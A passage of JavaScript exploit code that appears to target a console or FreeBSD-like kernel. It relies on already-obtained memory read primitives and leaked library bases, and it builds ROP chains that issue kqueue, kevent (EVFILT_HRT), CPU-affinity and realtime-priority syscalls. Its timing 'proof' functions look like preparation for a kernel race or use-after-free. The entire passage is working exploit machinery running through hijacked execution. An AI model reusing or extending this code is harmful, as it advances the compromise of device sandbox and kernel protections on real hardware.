? elapsed[elapsed.length - 1] : null,
spreadNs: spreadNs,
allSamplesValid: allSamplesValid,
everyElapsedInGate: everyElapsedInGate,
everyOvershootInGate: everyOvershootInGate,
passed: timingGatePassed };
const teardownPassed
= (!rwAddress || result.teardown.unmapRw.rc === 0)
&& (!rxAddress || result.teardown.unmapRx.rc === 0)
&& (writeFd < 0
|| result.teardown.closeWriteFd.rc === 0)
&& (execFd < 0 || execFd === writeFd
|| result.teardown.closeExecFd.rc === 0);
result.teardown.passed = teardownPassed;
const cleanupUncertain = !result.restorationVerified
|| !teardownPassed;
result.cleanupDeferred = cleanupUncertain;
result.pageReloadRequired = cleanupUncertain;
result.powerCycleRequired = cleanupUncertain;
if (cleanupUncertain) {
jitTscPacerUnknown = true;
hrtDeferredState = true;
}
if (!result.restorationVerified && !result.stage)
result.stage = "restore-scheduling";
if (!teardownPassed && !result.stage)
result.stage = "teardown";
if (!timingGatePassed && !result.stage)
result.stage = "timing-out-of-gate";
result.error = result.error || thrownError;
result.passed = executionCompleted
&& result.signatures.staticPassed
&& !!result.signatures.helper
&& result.signatures.helper.matched
&& frequencyPlausible && counterMonotonic
&& timingGatePassed && result.restorationVerified
&& teardownPassed && !result.error;
mark("JIT-TSC-PACER", "done passed=" + result.passed
+ " stage=" + (result.stage || "none")
+ " restored=" + result.restorationVerified
+ " teardown=" + teardownPassed);
return result;
};
const hrtDeferredKqs = [];
const hrtDeferredFds = [];
let hrtDeferredState = false;
const hrtDeleteBaselineProof = function () {
const CLOCK_MONOTONIC = 4, EVFILT_HRT = -15;
const EV_ADD = 0x0001, EV_DELETE = 0x0002;
const EV_ONESHOT = 0x0010, EV_ERROR = 0x4000;
const ENOENT = 2, EINTR = 4;
const IDENT = 0x48415230;
if (hrtDeferredState || hrtDeferredKqs.length)
return { proof: "HRT-DELETE-A0-CONTROL", passed: false,
stage: "deferred-kqueue-present",
cleanupDeferred: true,
heldKqs: hrtDeferredKqs.slice(0) };
const changes = alloc(0x40), del = alloc(0x20);
const bt = alloc(0x10), out = alloc(0x20);
const timeout = alloc(0x10), t0 = alloc(0x10), t1 = alloc(0x10);
changes.u8.fill(0); del.u8.fill(0); bt.u8.fill(0);
out.u8.fill(0); timeout.u8.fill(0);
t0.u8.fill(0); t1.u8.fill(0);
bt.dv.setUint32(0, 5, true);
timeout.dv.setUint32(0, 2, true);
const makeKevent = function (rec, off0, flags, data) {
rec.dv.setUint32(off0, IDENT, true);
rec.dv.setUint32(off0 + 4, 0, true);
rec.dv.setInt16(off0 + 8, EVFILT_HRT, true);
rec.dv.setUint16(off0 + 10, flags, true);
if (data) put(rec.dv, off0 + 16, data);
};
makeKevent(changes, 0, EV_ADD | EV_ONESHOT, bt.addr);
makeKevent(changes, 0x20, EV_DELETE, 0);
makeKevent(del, 0, EV_DELETE, 0);
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const invoke = function (fn) {
try {
const rc = fn() | 0;
let en = 0;
if (rc === -1) {
try { en = getErrno(); } catch (_) { en = -999; }
}
return { returned: true, rc: rc, errno: en };
} catch (e) {
return { returned: false, rc: -999, errno: -999,
error: (e && e.message) ? e.message : String(e) };
}
};
const clock = function (dst) {
dst.u8.fill(0);
return invoke(function () {
return sc(SYS.clock_gettime, CLOCK_MONOTONIC, dst.addr).i32;
});
};
const readNs = function (ts) {
const lo = ts.dv.getUint32(0, true) >>> 0;
const hi = ts.dv.getInt32(4, true);
const ns = ts.dv.getUint32(8, true) >>> 0;
if (hi < 0 || ns >= 1000000000) return NaN;
return (hi * 4294967296 + lo) * 1000000000 + ns;
};
const waitOnce = function () {
out.u8.fill(0); timeout.u8.fill(0);
timeout.dv.setUint32(0, 2, true);
return invoke(function () {
return sc(SYS.kevent, kq, 0, 0,
out.addr, 1, timeout.addr).i32;
});
};
const matchingEvent = function (wr) {
return wr && wr.rc === 1
&& (out.dv.getUint32(0, true) >>> 0) === IDENT
&& out.dv.getInt16(8, true) === EVFILT_HRT
&& !(out.dv.getUint16(10, true) & EV_ERROR);
};
let kq = -1, heldKq = null;
let kqResult = null, before = null, after = null, batch = null;
let removed = false, operationError = null, stage = null;
let deleteRetry = null, drain = null, drainRetry = null;
let closeResult = null, closeState = "not-created";
let cleanupDeferred = false, cleanupError = null;
const holdUnknownKq = function (reason) {
cleanupDeferred = true;
hrtDeferredState = true;
heldKq = kq;
closeState = "held-open-live-state-unknown-" + reason;
try { hrtDeferredKqs.push(kq); }
catch (_) { closeState += "-tracking-failed"; }
};
try {
kqResult = invoke(function () { return sc(SYS.kqueue).i32; });
if (kqResult.rc < 0) {
stage = "kqueue";
} else {
kq = kqResult.rc;
closeState = "open";
before = clock(t0);
batch = invoke(function () {
return sc(SYS.kevent, kq, changes.addr,
2, 0, 0, 0).i32;
});
after = clock(t1);
removed = batch.returned && batch.rc === 0;
if (!removed) stage = "batch-indeterminate";
}
} catch (e) {
stage = "operation-exception";
operationError = (e && e.message) ? e.message : String(e);
} finally {
if (kq >= 0) {
try {
if (!removed) {
deleteRetry = invoke(function () {
return sc(SYS.kevent, kq, del.addr,
1, 0, 0, 0).i32;
});
removed = deleteRetry.returned
&& (deleteRetry.rc === 0
|| (deleteRetry.rc === -1
&& deleteRetry.errno === ENOENT));
}
if (!removed) {
drain = waitOnce();
removed = matchingEvent(drain);
if (!removed && drain.rc === -1
&& drain.errno === EINTR) {
drainRetry = waitOnce();
removed = matchingEvent(drainRetry);
}
}
if (removed) {
closeResult = invoke(function () {
return sc(SYS.close, kq).i32;
});
if (!closeResult.returned)
closeState = "ambiguous-do-not-reuse-fd";
else if (closeResult.rc === 0)
closeState = "closed";
else
closeState = "close-returned-error-no-retry";
} else {
holdUnknownKq("no-definitive-removal");
}
} catch (e) {
cleanupError = (e && e.message)
? e.message : String(e);
if (!removed)
holdUnknownKq("cleanup-exception");
else if (closeState === "open")
closeState = "cleanup-exception-after-removal";
} finally {
if (!removed && !cleanupDeferred)
holdUnknownKq("cleanup-finally-guard");
kq = -1;
}
}
}
const cleanupVerified = removed && closeResult
&& closeResult.returned && closeResult.rc === 0;
const a = readNs(t0), z = readNs(t1);
const elapsedNs = before && after
&& before.rc === 0 && after.rc === 0
&& Number.isFinite(a) && Number.isFinite(z) && z >= a
? z - a : null;
if (cleanupDeferred) stage = "cleanup-deferred";
else if (closeState === "ambiguous-do-not-reuse-fd")
stage = "close-ambiguous";
else if (closeState === "close-returned-error-no-retry")
stage = "close-returned-error";
else if (cleanupError) stage = "cleanup-exception";
else if (!stage && elapsedNs === null) stage = "clock";
else if (!stage && elapsedNs >= 50000000) stage = "slow-completion";
return {
proof: "HRT-DELETE-A0-CONTROL", firmware: key,
risk: "low-risk pre-expiry control; detach wait has no kernel timeout",
noSignalSent: true, noWorker: true,
destructiveWorkAttempted: false, uafAttempted: false,
passed: !!batch && batch.returned && batch.rc === 0
&& elapsedNs !== null && elapsedNs < 50000000
&& cleanupVerified,
stage: stage, operationError: operationError,
cleanupError: cleanupError,
timerDeadlineNs: 5000000000,
kqueue: kqResult,
batch: batch, combinedAddDeleteNs: elapsedNs,
deleteRetry: deleteRetry, drain: drain,
drainRetry: drainRetry, close: closeResult,
closeState: closeState,
cleanupVerified: cleanupVerified,
cleanupDeferred: cleanupDeferred,
heldKq: heldKq,
deferredKqCount: hrtDeferredKqs.length
};
};
const hrtPreExpiryProof = function (count, core) {
const CLOCK_MONOTONIC = 4, EVFILT_HRT = -15;
const EV_ADD = 0x0001, EV_DELETE = 0x0002;
const EV_ONESHOT = 0x0010, EV_ERROR = 0x4000, EINTR = 4;
const CURRENT_TID = new int64(0xffffffff, 0xffffffff);
const IDENT = 0x48415231;
count = count === undefined ? 654 : (count | 0);
core = core === undefined ? 6 : (core | 0);
if (hrtDeferredState || hrtDeferredKqs.length)
return { proof: "HRT-PREEXPIRY-A1-CONTROL", passed: false,
stage: "deferred-kqueue-present",
cleanupDeferred: true,
heldKqs: hrtDeferredKqs.slice(0) };
if (!G.POP_R9_RET)
return { proof: "HRT-PREEXPIRY-A1-CONTROL", passed: false,
stage: "no-pop-r9" };
if (count < 1 || count > 760 || core < 0 || core >= 128)
return { proof: "HRT-PREEXPIRY-A1-CONTROL", passed: false,
stage: "arguments", count: count, core: core };
const savedMask = alloc(0x10), oneMask = alloc(0x10);
const checkMask = alloc(0x10), savedPrio = alloc(8);
const workPrio = alloc(8), checkPrio = alloc(8);
const bt = alloc(0x10), addKev = alloc(0x20);
const delKev = alloc(0x20), out = alloc(0x20);
const timeout = alloc(0x10), sink = alloc(8);
const ts = [alloc(0x10), alloc(0x10), alloc(0x10), alloc(0x10)];
const clockRc = [alloc(8), alloc(8), alloc(8), alloc(8)];
const addRcBuf = alloc(8), delRcBuf = alloc(8);
const nativeAffRc = alloc(8), nativePrioRc = alloc(8);
const all = [savedMask, oneMask, checkMask, savedPrio,
workPrio, checkPrio, bt, addKev, delKev, out,
timeout, sink, addRcBuf, delRcBuf,
nativeAffRc, nativePrioRc]
.concat(ts).concat(clockRc);
for (let i = 0; i < all.length; i++) all[i].u8.fill(0);
for (let i = 0; i < clockRc.length; i++)
clockRc[i].dv.setUint32(0, 0x7f7f7f7f, true);
addRcBuf.dv.setUint32(0, 0x7f7f7f7f, true);
delRcBuf.dv.setUint32(0, 0x7f7f7f7f, true);
nativeAffRc.dv.setUint32(0, 0x7f7f7f7f, true);
nativePrioRc.dv.setUint32(0, 0x7f7f7f7f, true);
bt.dv.setUint32(0, 5, true);
const makeKevent = function (rec, flags, data) {
rec.dv.setUint32(0, IDENT, true);
rec.dv.setUint32(4, 0, true);
rec.dv.setInt16(8, EVFILT_HRT, true);
rec.dv.setUint16(10, flags, true);
if (data) put(rec.dv, 16, data);
};
makeKevent(addKev, EV_ADD | EV_ONESHOT, bt.addr);
makeKevent(delKev, EV_DELETE, 0);
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const invoke = function (fn) {
try {
const rc = fn() | 0;
let en = 0;
if (rc === -1) {
try { en = getErrno(); } catch (_) { en = -999; }
}
return { returned: true, rc: rc, errno: en };
} catch (e) {
return { returned: false, rc: -999, errno: -999,
error: (e && e.message) ? e.message : String(e) };
}
};
const bytesEqual = function (a, b, n) {
try {
for (let i = 0; i < n; i++)
if (a.u8[i] !== b.u8[i]) return false;
return true;
} catch (_) { return false; }
};
const bytesHex = function (a, n) {
try {
let s = "";
for (let i = 0; i < n; i++)
s += (a.u8[i] < 16 ? "0" : "")
+ a.u8[i].toString(16);
return s;
} catch (_) { return "<unreadable>"; }
};
const getAffinity = function (dst) {
return invoke(function () {
dst.u8.fill(0);
return sc(SYS.cpuset_getaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, dst.addr).i32;
});
};
const setAffinity = function (src) {
return invoke(function () {
return sc(SYS.cpuset_setaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, src.addr).i32;
});
};
const getPriority = function (dst) {
return invoke(function () {
dst.u8.fill(0);
return sc(SYS.rtprio_thread, RTP_LOOKUP,
0, dst.addr).i32;
});
};
const setPriority = function (src) {
return invoke(function () {
return sc(SYS.rtprio_thread, RTP_SET,
0, src.addr).i32;
});
};
const verifyAttrs = function (mask, prio) {
const ar = getAffinity(checkMask);
const pr = getPriority(checkPrio);
return {
affinity: ar, priority: pr,
affinityMatches: ar.rc === 0
&& bytesEqual(checkMask, mask, 16),
priorityMatches: pr.rc === 0
&& bytesEqual(checkPrio, prio, 4),
mask: bytesHex(checkMask, 16),
rtprio: bytesHex(checkPrio, 4)
};
};
const readNs = function (rec) {
try {
const lo = rec.dv.getUint32(0, true) >>> 0;
const hi = rec.dv.getInt32(4, true);
const ns = rec.dv.getUint32(8, true) >>> 0;
if (hi < 0 || ns >= 1000000000) return NaN;
return (hi * 4294967296 + lo) * 1000000000 + ns;
} catch (_) { return NaN; }
};
const readRc = function (rec) {
try { return rec.dv.getInt32(0, true); }
catch (_) { return -999; }
};
const savedAffinityRead = getAffinity(savedMask);
const savedPriorityRead = getPriority(savedPrio);
if (savedAffinityRead.rc !== 0 || savedPriorityRead.rc !== 0)
return { proof: "HRT-PREEXPIRY-A1-CONTROL", passed: false,
stage: "save-attributes",
affinity: savedAffinityRead,
priority: savedPriorityRead };
let anyCore = false;
for (let i = 0; i < 16; i++)
anyCore = anyCore || savedMask.u8[i] !== 0;
const coreAllowed = !!(savedMask.u8[(core / 8) | 0]
& (1 << (core & 7)));
if (!anyCore || !coreAllowed)
return { proof: "HRT-PREEXPIRY-A1-CONTROL", passed: false,
stage: anyCore ? "core-not-in-saved-mask"
: "empty-affinity",
core: core, savedMask: bytesHex(savedMask, 16) };
oneMask.u8[(core / 8) | 0] = 1 << (core & 7);
workPrio.dv.setUint16(0, RTP_PRIO_REALTIME, true);
workPrio.dv.setUint16(2, RTP, true);
let kq = -1, heldKq = null;
const kqResult = invoke(function () { return sc(SYS.kqueue).i32; });
if (kqResult.rc < 0)
return { proof: "HRT-PREEXPIRY-A1-CONTROL", passed: false,
stage: "kqueue", kqueue: kqResult };
kq = kqResult.rc;
let done = null, buildError = null;
try {
let b = chain(paceCtx)
.args([CLOCK_MONOTONIC, ts[0].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(clockRc[0].addr)
.args([kq, addKev.addr, 1, 0, 0, 0])
.call(stubAddr.get(SYS.kevent))
.saveRax(addRcBuf.addr)
.args([CLOCK_MONOTONIC, ts[1].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(clockRc[1].addr);
for (let i = 0; i < count; i++)
b = b.call(stubAddr.get(SYS.getpid)).saveRax(sink.addr);
b = b.args([CLOCK_MONOTONIC, ts[2].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(clockRc[2].addr)
.args([kq, delKev.addr, 1, 0, 0, 0])
.call(stubAddr.get(SYS.kevent))
.saveRax(delRcBuf.addr)
.args([CLOCK_MONOTONIC, ts[3].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(clockRc[3].addr)
.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, savedMask.addr])
.call(stubAddr.get(SYS.cpuset_setaffinity))
.saveRax(nativeAffRc.addr)
.args([RTP_SET, 0, savedPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(nativePrioRc.addr);
done = b.end();
} catch (e) {
buildError = (e && e.message) ? e.message : String(e);
}
if (!done) {
const cr = invoke(function () { return sc(SYS.close, kq).i32; });
return { proof: "HRT-PREEXPIRY-A1-CONTROL", passed: false,
stage: "build-chain", error: buildError,
close: cr };
}
let stage = null, operationError = null, cleanupError = null;
let setAffinityResult = null, setPriorityResult = null;
let requestedReadback = null, chainAttempted = false;
let chainReturned = false, restoredReadback = null;
let restoreAffinity = null, restorePriority = null;
let retryAffinity = null, retryPriority = null;
let schedulingRestored = false;
let removed = false, drain = null, drainRetry = null;
let closeResult = null, closeState = "open";
let cleanupDeferred = false;
const holdUnknownKq = function (reason) {
cleanupDeferred = true;
hrtDeferredState = true;
heldKq = kq;
closeState = "held-open-live-state-unknown-" + reason;
try { hrtDeferredKqs.push(kq); }
catch (_) { closeState += "-tracking-failed"; }
};
const waitOnce = function () {
return invoke(function () {
out.u8.fill(0); timeout.u8.fill(0);
timeout.dv.setUint32(0, 2, true);
return sc(SYS.kevent, kq, 0, 0,
out.addr, 1, timeout.addr).i32;
});
};
const matchingEvent = function (wr) {
try {
return wr && wr.rc === 1
&& (out.dv.getUint32(0, true) >>> 0) === IDENT
&& out.dv.getInt16(8, true) === EVFILT_HRT
&& !(out.dv.getUint16(10, true) & EV_ERROR);
} catch (_) { return false; }
};
try {
setAffinityResult = setAffinity(oneMask);
if (setAffinityResult.rc !== 0) {
stage = "set-affinity";
} else {
setPriorityResult = setPriority(workPrio);
if (setPriorityResult.rc !== 0) stage = "set-priority";
}
if (!stage) {
requestedReadback = verifyAttrs(oneMask, workPrio);
if (!requestedReadback.affinityMatches
|| !requestedReadback.priorityMatches) {
stage = "verify-requested-attributes";
} else {
chainAttempted = true;
fireCtx(paceCtx, done.insts, done.targetIdx);
chainReturned = true;
}
}
} catch (e) {
stage = "operation-exception";
operationError = (e && e.message) ? e.message : String(e);
} finally {
try {
restoreAffinity = setAffinity(savedMask);
restorePriority = setPriority(savedPrio);
restoredReadback = verifyAttrs(savedMask, savedPrio);
if (restoreAffinity.rc !== 0
|| !restoredReadback.affinityMatches)
retryAffinity = setAffinity(savedMask);
if (restorePriority.rc !== 0
|| !restoredReadback.priorityMatches)
retryPriority = setPriority(savedPrio);
if (retryAffinity || retryPriority)
restoredReadback = verifyAttrs(savedMask, savedPrio);
schedulingRestored = restoredReadback.affinityMatches
&& restoredReadback.priorityMatches;
} catch (e) {
cleanupError = "schedule-restore: "
+ ((e && e.message) ? e.message : String(e));
}
removed = !chainAttempted
|| (chainReturned && readRc(delRcBuf) === 0);
try {
if (!removed) {
drain = waitOnce();
removed = matchingEvent(drain);
if (!removed && drain.rc === -1
&& drain.errno === EINTR) {
drainRetry = waitOnce();
removed = matchingEvent(drainRetry);
}
}
if (removed) {
closeResult = invoke(function () {
return sc(SYS.close, kq).i32;
});
if (!closeResult.returned)
holdUnknownKq("close-ambiguous");
else if (closeResult.rc === 0)
closeState = "closed";
else
holdUnknownKq("close-returned-error");
} else {
holdUnknownKq("no-definitive-removal");
}
} catch (e) {
const m = (e && e.message) ? e.message : String(e);
cleanupError = cleanupError
? cleanupError + "; kq-cleanup: " + m
: "kq-cleanup: " + m;
if (!cleanupDeferred)
holdUnknownKq("cleanup-exception");
} finally {
if (!removed && !cleanupDeferred)
holdUnknownKq("cleanup-finally-guard");
kq = -1;
}
}
const cRc = clockRc.map(readRc);
const times = ts.map(readNs);
const clocksOk = chainReturned
&& cRc.every(function (v) { return v === 0; })
&& times.every(function (v) { return Number.isFinite(v); })
&& times[0] <= times[1] && times[1] <= times[2]
&& times[2] <= times[3];
const armNs = clocksOk ? times[1] - times[0] : null;
const pacedNs = clocksOk ? times[2] - times[1] : null;
const preDeleteFromT0Ns = clocksOk ? times[2] - times[0] : null;
const ageUpperNs = clocksOk ? times[3] - times[0] : null;
const deleteBracketNs = clocksOk ? times[3] - times[2] : null;
const addRc = readRc(addRcBuf), deleteRc = readRc(delRcBuf);
const cleanupVerified = removed && closeResult
&& closeResult.returned && closeResult.rc === 0;
if (cleanupDeferred) stage = "cleanup-deferred";
else if (!schedulingRestored) stage = "restore-scheduling";
else if (closeState === "ambiguous-do-not-reuse-fd")
stage = "close-ambiguous";
else if (closeState === "close-returned-error-no-retry")
stage = "close-returned-error";
else if (!stage && (!chainReturned || addRc !== 0 || deleteRc !== 0))
stage = "native-chain-result";
else if (!stage && !clocksOk) stage = "clock";
else if (!stage && ageUpperNs >= 500000) stage = "timing-too-late";
else if (!stage && deleteBracketNs >= 50000)
stage = "delete-slow-possible-queued-branch";
else if (!stage && !cleanupVerified) stage = "cleanup";
return {
proof: "HRT-PREEXPIRY-A1-CONTROL", firmware: key,
risk: "low-risk 5s pre-expiry timing control; EV_DELETE has no timeout",
intentionalSignalSent: false, workerUsed: false,
destructiveWorkAttempted: false, uafAttempted: false,
queuedBranchIntended: false,
passed: !stage && chainReturned && addRc === 0
&& deleteRc === 0 && clocksOk
&& ageUpperNs < 500000 && deleteBracketNs < 50000
&& schedulingRestored && cleanupVerified,
stage: stage, count: count, core: core,
timerDeadlineNs: 5000000000,
operationError: operationError, cleanupError: cleanupError,
setAffinity: setAffinityResult, setPriority: setPriorityResult,
requestedReadback: requestedReadback,
chainAttempted: chainAttempted, chainReturned: chainReturned,
syscallRc: { clock: cRc, add: addRc, delete: deleteRc,
nativeRestoreAffinity: readRc(nativeAffRc),
nativeRestorePriority: readRc(nativePrioRc) },
timingNs: { arm: armNs, paced: pacedNs,
preDeleteFromT0: preDeleteFromT0Ns,
ageUpper: ageUpperNs,
deleteBracket: deleteBracketNs },
saved: { mask: bytesHex(savedMask, 16),
rtprio: bytesHex(savedPrio, 4) },
restoreAffinity: restoreAffinity,
restorePriority: restorePriority,
retryAffinity: retryAffinity,
retryPriority: retryPriority,
restorationVerified: schedulingRestored,
restoredReadback: restoredReadback,
drain: drain, drainRetry: drainRetry,
close: closeResult, closeState: closeState,
cleanupVerified: cleanupVerified,
cleanupDeferred: cleanupDeferred,
heldKq: heldKq,
deferredKqCount: hrtDeferredKqs.length
};
};
let hrtExpiryConsumeAttempted = false;
const hrtExpiryConsumeProof = function (core) {
const CLOCK_MONOTONIC = 4, EVFILT_HRT = -15;
const EV_ADD = 0x0001, EV_ONESHOT = 0x0010;
const EV_ERROR = 0x4000;
const CURRENT_TID = new int64(0xffffffff, 0xffffffff);
const IDENT = 0x48415232;
const DEADLINE_NS = 400000, WAIT_TIMEOUT_NS = 100000000;
core = core === undefined ? 6 : (core | 0);
if (hrtDeferredState || hrtDeferredKqs.length)
return { proof: "HRT-EXPIRY-CONSUME-A2-CONTROL",
passed: false, stage: "deferred-kqueue-present",
cleanupDeferred: true,
heldKqs: hrtDeferredKqs.slice(0) };
if (!G.POP_R9_RET)
return { proof: "HRT-EXPIRY-CONSUME-A2-CONTROL",
passed: false, stage: "no-pop-r9" };
if (core < 0 || core >= 128)
return { proof: "HRT-EXPIRY-CONSUME-A2-CONTROL",
passed: false, stage: "arguments", core: core };
if (hrtExpiryConsumeAttempted)
return { proof: "HRT-EXPIRY-CONSUME-A2-CONTROL",
passed: false, stage: "already-attempted" };
hrtExpiryConsumeAttempted = true;
const savedMask = alloc(0x10), oneMask = alloc(0x10);
const checkMask = alloc(0x10), savedPrio = alloc(8);
const workPrio = alloc(8), checkPrio = alloc(8);
const bt = alloc(0x10), addKev = alloc(0x20);
const out = alloc(0x20), waitTimeout = alloc(0x10);
const ts = [alloc(0x10), alloc(0x10), alloc(0x10)];
const clockRc = [alloc(8), alloc(8), alloc(8)];
const addRcBuf = alloc(8), waitRcBuf = alloc(8);
const nativeAffRc = alloc(8), nativePrioRc = alloc(8);
const all = [savedMask, oneMask, checkMask, savedPrio,
workPrio, checkPrio, bt, addKev, out, waitTimeout,
addRcBuf, waitRcBuf, nativeAffRc, nativePrioRc]
.concat(ts).concat(clockRc);
for (let i = 0; i < all.length; i++) all[i].u8.fill(0);
for (let i = 0; i < clockRc.length; i++)
clockRc[i].dv.setUint32(0, 0x7f7f7f7f, true);
addRcBuf.dv.setUint32(0, 0x7f7f7f7f, true);
waitRcBuf.dv.setUint32(0, 0x7f7f7f7f, true);
nativeAffRc.dv.setUint32(0, 0x7f7f7f7f, true);
nativePrioRc.dv.setUint32(0, 0x7f7f7f7f, true);
bt.dv.setUint32(8, 0xeb1c432c, true);
bt.dv.setUint32(12, 0x001a36e2, true);
waitTimeout.dv.setUint32(8, WAIT_TIMEOUT_NS, true);
addKev.dv.setUint32(0, IDENT, true);
addKev.dv.setUint32(4, 0, true);
addKev.dv.setInt16(8, EVFILT_HRT, true);
addKev.dv.setUint16(10, EV_ADD | EV_ONESHOT, true);
put(addKev.dv, 16, bt.addr);
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const invoke = function (fn) {
try {
const rc = fn() | 0;
let en = 0;
if (rc === -1) {
try { en = getErrno(); } catch (_) { en = -999; }
}
return { returned: true, rc: rc, errno: en };
} catch (e) {
return { returned: false, rc: -999, errno: -999,
error: (e && e.message) ? e.message : String(e) };
}
};
const bytesEqual = function (a, b, n) {
try {
for (let i = 0; i < n; i++)
if (a.u8[i] !== b.u8[i]) return false;
return true;
} catch (_) { return false; }
};
const bytesHex = function (a, n) {
try {
let s = "";
for (let i = 0; i < n; i++)
s += (a.u8[i] < 16 ? "0" : "")
+ a.u8[i].toString(16);
return s;
} catch (_) { return "<unreadable>"; }
};
const getAffinity = function (dst) {
return invoke(function () {
dst.u8.fill(0);
return sc(SYS.cpuset_getaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, dst.addr).i32;
});
};
const setAffinity = function (src) {
return invoke(function () {
return sc(SYS.cpuset_setaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, src.addr).i32;
});
};
const getPriority = function (dst) {
return invoke(function () {
dst.u8.fill(0);
return sc(SYS.rtprio_thread, RTP_LOOKUP,
0, dst.addr).i32;
});
};
const setPriority = function (src) {
return invoke(function () {
return sc(SYS.rtprio_thread, RTP_SET,
0, src.addr).i32;
});
};
const verifyAttrs = function (mask, prio) {
const ar = getAffinity(checkMask);
const pr = getPriority(checkPrio);
return {
affinity: ar, priority: pr,
affinityMatches: ar.rc === 0
&& bytesEqual(checkMask, mask, 16),
priorityMatches: pr.rc === 0
&& bytesEqual(checkPrio, prio, 4),
mask: bytesHex(checkMask, 16),
rtprio: bytesHex(checkPrio, 4)
};
};
const readNs = function (rec) {
try {
const lo = rec.dv.getUint32(0, true) >>> 0;
const hi = rec.dv.getInt32(4, true);
const ns = rec.dv.getUint32(8, true) >>> 0;
if (hi < 0 || ns >= 1000000000) return NaN;
return (hi * 4294967296 + lo) * 1000000000 + ns;
} catch (_) { return NaN; }
};
const readRc = function (rec) {
try { return rec.dv.getInt32(0, true); }
catch (_) { return -999; }
};
const matchingEvent = function () {
try {
return readRc(waitRcBuf) === 1
&& (out.dv.getUint32(0, true) >>> 0) === IDENT
&& out.dv.getInt16(8, true) === EVFILT_HRT
&& !(out.dv.getUint16(10, true) & EV_ERROR);
} catch (_) { return false; }
};
const savedAffinityRead = getAffinity(savedMask);
const savedPriorityRead = getPriority(savedPrio);
if (savedAffinityRead.rc !== 0 || savedPriorityRead.rc !== 0)
return { proof: "HRT-EXPIRY-CONSUME-A2-CONTROL",
passed: false, stage: "save-attributes",
affinity: savedAffinityRead,
priority: savedPriorityRead };
let anyCore = false;
for (let i = 0; i < 16; i++)
anyCore = anyCore || savedMask.u8[i] !== 0;
const coreAllowed = !!(savedMask.u8[(core / 8) | 0]
& (1 << (core & 7)));
if (!anyCore || !coreAllowed)
return { proof: "HRT-EXPIRY-CONSUME-A2-CONTROL",
passed: false,
stage: anyCore ? "core-not-in-saved-mask"
: "empty-affinity",
core: core, savedMask: bytesHex(savedMask, 16) };
oneMask.u8[(core / 8) | 0] = 1 << (core & 7);
workPrio.dv.setUint16(0, RTP_PRIO_REALTIME, true);
workPrio.dv.setUint16(2, RTP, true);
let kq = -1, heldKq = null;
const kqResult = invoke(function () { return sc(SYS.kqueue).i32; });
if (kqResult.rc < 0)
return { proof: "HRT-EXPIRY-CONSUME-A2-CONTROL",
passed: false, stage: "kqueue", kqueue: kqResult };
kq = kqResult.rc;
let done = null, buildError = null;
try {
done = chain(paceCtx)
.args([CLOCK_MONOTONIC, ts[0].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(clockRc[0].addr)
.args([kq, addKev.addr, 1, 0, 0, 0])
.call(stubAddr.get(SYS.kevent))
.saveRax(addRcBuf.addr)
.args([CLOCK_MONOTONIC, ts[1].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(clockRc[1].addr)
.args([kq, 0, 0, out.addr, 1, waitTimeout.addr])
.call(stubAddr.get(SYS.kevent))
.saveRax(waitRcBuf.addr)
.args([CLOCK_MONOTONIC, ts[2].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(clockRc[2].addr)
.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, savedMask.addr])
.call(stubAddr.get(SYS.cpuset_setaffinity))
.saveRax(nativeAffRc.addr)
.args([RTP_SET, 0, savedPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(nativePrioRc.addr)
.end();
} catch (e) {
buildError = (e && e.message) ? e.message : String(e);
}
if (!done) {
const cr = invoke(function () { return sc(SYS.close, kq).i32; });
return { proof: "HRT-EXPIRY-CONSUME-A2-CONTROL",
passed: false, stage: "build-chain",
error: buildError, close: cr };
}
let stage = null, operationError = null, cleanupError = null;
let setAffinityResult = null, setPriorityResult = null;
let requestedReadback = null, chainAttempted = false;
let chainReturned = false, restoredReadback = null;
let restoreAffinity = null, restorePriority = null;
let retryAffinity = null, retryPriority = null;
let schedulingRestored = false, eventConsumed = false;
let closeResult = null, closeState = "open";
let cleanupDeferred = false;
const holdUnknownKq = function (reason) {
cleanupDeferred = true;
hrtDeferredState = true;
heldKq = kq;
closeState = "held-open-live-state-unknown-" + reason;
try { hrtDeferredKqs.push(kq); }
catch (_) { closeState += "-tracking-failed"; }
};
try {
setAffinityResult = setAffinity(oneMask);
if (setAffinityResult.rc !== 0) {
stage = "set-affinity";
} else {
setPriorityResult = setPriority(workPrio);
if (setPriorityResult.rc !== 0) stage = "set-priority";
}
if (!stage) {
requestedReadback = verifyAttrs(oneMask, workPrio);
if (!requestedReadback.affinityMatches
|| !requestedReadback.priorityMatches) {
stage = "verify-requested-attributes";
} else {
chainAttempted = true;
fireCtx(paceCtx, done.insts, done.targetIdx);
chainReturned = true;
}
}
} catch (e) {
stage = "operation-exception";
operationError = (e && e.message) ? e.message : String(e);
} finally {
try {
restoreAffinity = setAffinity(savedMask);
restorePriority = setPriority(savedPrio);
restoredReadback = verifyAttrs(savedMask, savedPrio);
if (restoreAffinity.rc !== 0
|| !restoredReadback.affinityMatches)
retryAffinity = setAffinity(savedMask);
if (restorePriority.rc !== 0
|| !restoredReadback.priorityMatches)
retryPriority = setPriority(savedPrio);
if (retryAffinity || retryPriority)
